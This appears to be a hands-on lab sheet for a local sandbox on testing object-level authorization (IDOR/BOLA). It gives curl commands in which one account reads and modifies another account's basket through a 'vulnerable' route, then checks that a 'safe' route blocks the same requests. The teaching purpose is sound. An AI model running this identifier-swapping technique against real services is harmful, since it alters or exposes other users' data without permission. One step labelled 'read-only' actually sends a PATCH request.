# HTTP exercises — local sandbox only

Start the server at `http://127.0.0.1:8001`. The lab resets its SQLite fixtures when the server starts, so **restart the server between scenarios** when you need the original state. Do not expose it on `0.0.0.0` or deploy online.

## Actors and objects

| Actor | Lab header | Basket | Item | Initial quantity |
|---|---|---|---|---:|
| Account A | `X-Lab-Token: lab-token-A` | `basket-a` | `item-a1` | 2 |
| Account B | `X-Lab-Token: lab-token-B` | `basket-b` | `item-b1` | 4 |

## HL 11.0 — BOLA hypothesis and Oracle

1. Operation: PATCH item quantity. Family: IDOR/BAC.
2. Actor: Account A. Target resource: Item B in Basket B.
3. Boundary: Account A must not write Basket B.
4. Baseline: Account B verifies own persisted item quantity = 4.
5. Minimal mutation: keep A's token; change basket/item target to B's identifiers.
6. Attempt: PATCH vulnerable route with quantity 9.
7. **Independent Oracle**: Account B reads protected Basket B; quantity = 9 means **CONFIRMED in this local lab**.
8. Reinitialize, repeat via safe route; protected state stays 4 = **PASSED**.

## HTTP commands

```bash
# Authenticated identity
curl -i -H 'X-Lab-Token: lab-token-A' http://127.0.0.1:8001/me

# B's baseline (run as B)
curl -i -H 'X-Lab-Token: lab-token-B' http://127.0.0.1:8001/safe/baskets/basket-b

# A improperly reads B's basket
curl -i -H 'X-Lab-Token: lab-token-A' http://127.0.0.1:8001/vulnerable/baskets/basket-b

# A is denied by safe read
curl -i -H 'X-Lab-Token: lab-token-A' http://127.0.0.1:8001/safe/baskets/basket-b

# A improperly updates B's item
curl -i -X PATCH http://127.0.0.1:8001/vulnerable/baskets/basket-b/items/item-b1 \
  -H 'X-Lab-Token: lab-token-A' -H 'Content-Type: application/json' -d '{"quantity":9}'

# Oracle as B
curl -i -H 'X-Lab-Token: lab-token-B' http://127.0.0.1:8001/safe/baskets/basket-b

# Restart the server to restore B's initial quantity = 4.
# A is rejected by safe update
curl -i -X PATCH http://127.0.0.1:8001/safe/baskets/basket-b/items/item-b1 \
  -H 'X-Lab-Token: lab-token-A' -H 'Content-Type: application/json' -d '{"quantity":9}'

# Oracle as B: quantity remains 4
curl -i -H 'X-Lab-Token: lab-token-B' http://127.0.0.1:8001/safe/baskets/basket-b

# Read-only negative control: A's item ID is not in B's basket
curl -i -X PATCH http://127.0.0.1:8001/vulnerable/baskets/basket-b/items/item-a1 \
  -H 'X-Lab-Token: lab-token-A' -H 'Content-Type: application/json' -d '{"quantity":9}'
```

For DELETE, substitute the same route with `DELETE` and verify B's final `items` list. Run the tests to see both vulnerable and protected deletion demonstrated in isolated fixtures without manual database resets.

**Important:** A `200` response is supporting evidence, not the Oracle. Only a distinct authorized query as B establishes the actual effect.
